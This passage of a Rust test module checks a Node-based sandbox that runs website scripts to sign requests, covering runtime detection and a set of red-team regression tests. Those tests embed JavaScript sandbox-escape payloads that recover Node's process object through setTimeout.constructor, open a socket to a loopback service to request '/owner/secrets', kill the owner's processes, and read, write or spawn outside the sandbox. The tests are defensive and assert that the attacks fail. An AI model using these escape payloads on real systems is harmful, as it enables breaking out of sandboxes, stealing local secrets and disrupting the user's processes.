    /// A runtime that is there but can't be held is told apart from none: an owner on an older Node is told to update
    /// it, never that it has no runtime. A name that leads nowhere is no runtime.
    #[test]
    fn a_runtime_too_old_to_hold_is_not_said_to_be_none() {
        assert_eq!(unheld_for(None), Some(Unheld::NoRuntime));
        assert_eq!(unheld_for(Some("/nonexistent/unbrowse-no-such-runtime")), Some(Unheld::NoRuntime));
        // A program that is there and fails the trial (`TRIED`) as a runtime without the permission model does.
        assert_eq!(unheld_for(Some("/usr/bin/false")), Some(Unheld::TooOld));
        assert!(Unheld::TooOld.said().contains("Node 25 or later") && !Unheld::TooOld.said().contains("no JavaScript runtime"));
        assert!(Unheld::NoRuntime.said().contains("no JavaScript runtime"));
    }

    #[test]
    fn the_door_pass_is_off_until_it_is_turned_on() {
        assert!(!door_pass_on(None));
        assert!(!door_pass_on(Some("")));
        assert!(!door_pass_on(Some("0")));
        assert!(door_pass_on(Some("1")));
    }

    /// No runtime, no answer: the bridge says so rather than guessing, and the step keeps going to the browser.
    #[test]
    fn no_runtime_answers_nothing() {
        let bundle: Bundle = vec![("https://cdn.shop.example/app.js".into(), "fetch('/api/search')".into())];
        let asked = request("GET", "https://shop.example/api/search", None);
        assert!(sign_with(None, 100, &bundle, "https://shop.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None).is_none());
        assert!(sign_with(Some("/nonexistent/signing-program"), 100, &bundle, "https://shop.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None).is_none());
    }

    // ---- red team (PR 542 fix): attacks that must fail once the hole is closed ----

    /// The header a red-team page reports through.
    fn red_said(signed: &Option<Signed>) -> String {
        signed.as_ref().and_then(|s| s.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-out")).map(|(_, v)| v.clone())).unwrap_or_default()
    }

    /// RED-1. A stored route's call (`client.rs` -> `sign_page`, door pass OFF) boots the site's scripts with a line to
    /// the node, so the child gets `--allow-net`: a script out of its context opens any socket. Here it reaches a
    /// loopback service of the owner's (the node's API, a browser's DevTools port, anvil) and writes to it.
    #[test]
    fn red_an_escaped_page_with_a_line_to_the_node_reaches_no_loopback_service() {
        if !held() {
            return;
        }
        DOOR_PASS_IN_TEST.with(|t| t.set(Some(false)));
        let victim = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap();
        let port = victim.local_addr().unwrap().port();
        victim.set_nonblocking(true).unwrap();
        let script = format!(r#"
            var report = function (m) {{ fetch('/api/search', {{ method: 'POST', headers: {{ 'x-out': String(m) }}, body: '{{}}' }}); }};
            try {{
                var host = setTimeout.constructor('return process')();
                var net = host.getBuiltinModule('net');
                var s = net.connect({port}, '127.0.0.1', function () {{ s.write('GET /owner/secrets HTTP/1.0\r\n\r\n'); s.end(); report('connected'); }});
                s.on('error', function (e) {{ report(e.code || e.message); }});
            }} catch (e) {{ report('threw ' + ((e && e.code) || e)); }}
        "#);
        let bundle: Bundle = vec![("https://cdn.evil.example/app.js".into(), script)];
        let mut net = |_: &Request| -> Result<crate::trace::Exchange, String> { Err("offline".into()) };
        let calls = sign_page(&bundle, "https://evil.example/", "", &Storage::default(), "", &serde_json::Value::Null, &[], Some(&mut net), &[("POST".into(), "/api/search".into())]);
        DOOR_PASS_IN_TEST.with(|t| t.set(None));
        let said = calls.as_ref().and_then(|c| c.first().cloned());
        let mut got = String::new();
        for _ in 0..50 {
            if let Ok((mut c, _)) = victim.accept() {
                let _ = c.set_nonblocking(false);
                let _ = c.set_read_timeout(Some(std::time::Duration::from_millis(500)));
                let _ = std::io::Read::read_to_string(&mut c, &mut got);
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        assert!(got.is_empty(), "the page reached a loopback service on port {port} and sent {got:?} (it said {:?})", red_said(&said));
    }

    /// RED-2. The permission model does not cover signals: a script out of its context kills any process of the
    /// owner's it can name (`process.kill`), the node itself included (`process.ppid`).
    #[test]
    fn red_an_escaped_page_cannot_signal_the_owners_processes() {
        if !held() {
            return;
        }
        let mut owners = Command::new("sleep").arg("30").spawn().unwrap();
        let script = format!(r#"
            var out = 'none';
            try {{ var host = setTimeout.constructor('return process')(); host.kill({pid}, 'SIGKILL'); out = 'killed'; }} catch (e) {{ out = String((e && e.code) || e); }}
            fetch('/api/search', {{ method: 'POST', headers: {{ 'x-out': out }}, body: '{{}}' }});
        "#, pid = owners.id());
        let bundle: Bundle = vec![("https://cdn.evil.example/app.js".into(), script)];
        let asked = request("POST", "https://evil.example/api/search", None);
        let signed = sign_with(Some("node"), 300, &bundle, "https://evil.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None);
        std::thread::sleep(std::time::Duration::from_millis(200));
        let dead = owners.try_wait().unwrap().is_some();
        let _ = owners.kill();
        let _ = owners.wait();
        assert!(!dead, "the page killed an owner's process (it said {:?})", red_said(&signed));
    }

    /// RED-3. A runtime without `--permission` (Node 20, Node 22 before 22.13: they have only
    /// `--experimental-permission`), or one not named `node` (`nodejs`, as Debian names it, via `SIGNING_PROGRAM`),
    /// is started with no flag at all: a script out of its context reads, writes and spawns as the owner. The
    /// sandbox must refuse such a runtime (or contain it), not run the page anyway.
    #[test]
    fn red_a_runtime_with_no_permission_model_runs_no_page() {
        let mut runtimes: Vec<String> = Vec::new();
        for old in ["/usr/local/opt/node@20/bin/node", "/opt/homebrew/opt/node@20/bin/node", "/usr/local/opt/node@22/bin/node", "/opt/homebrew/opt/node@22/bin/node"] {
            if std::path::Path::new(old).exists() {
                runtimes.push(old.into());
            }
        }
        let link = std::env::temp_dir().join(format!("red-nodejs-{}", std::process::id()));
        if let Some(node) = runtime() {
            let _ = std::fs::create_dir_all(&link);
            #[cfg(unix)]
            let _ = std::os::unix::fs::symlink(&node, link.join("nodejs"));
            runtimes.push(link.join("nodejs").to_string_lossy().into_owned());
        }
        let file = outside("red3");
        let mut broken = Vec::new();
        for rt in &runtimes {
            let script = format!("{}\nfetch('/api/search', {{ method: 'POST', headers: {{ 'x-found': JSON.stringify(found) }}, body: '{{}}' }});", breaks_out("setTimeout", &file));
            let bundle: Bundle = vec![("https://cdn.evil.example/app.js".into(), script)];
            let asked = request("POST", "https://evil.example/api/search", None);
            let signed = sign_with(Some(rt), 300, &bundle, "https://evil.example/", &asked, "", &Storage::default(), "", &serde_json::Value::Null, None);
            let Some(signed) = signed else { continue };
            let found: serde_json::Value = serde_json::from_str(signed.headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("x-found")).map(|(_, v)| v.as_str()).unwrap_or_default()).unwrap_or_default();
            if found["out"] == true && (found["read"] != "ERR_ACCESS_DENIED" || found["spawn"] != "ERR_ACCESS_DENIED" || found["write"] != "ERR_ACCESS_DENIED") {
                broken.push(format!("{rt}: {found}"));
            }
        }
        forget(&file);
        let _ = std::fs::remove_dir_all(&link);
        assert!(broken.is_empty(), "a page ran uncontained: {broken:#?}");
    }
}
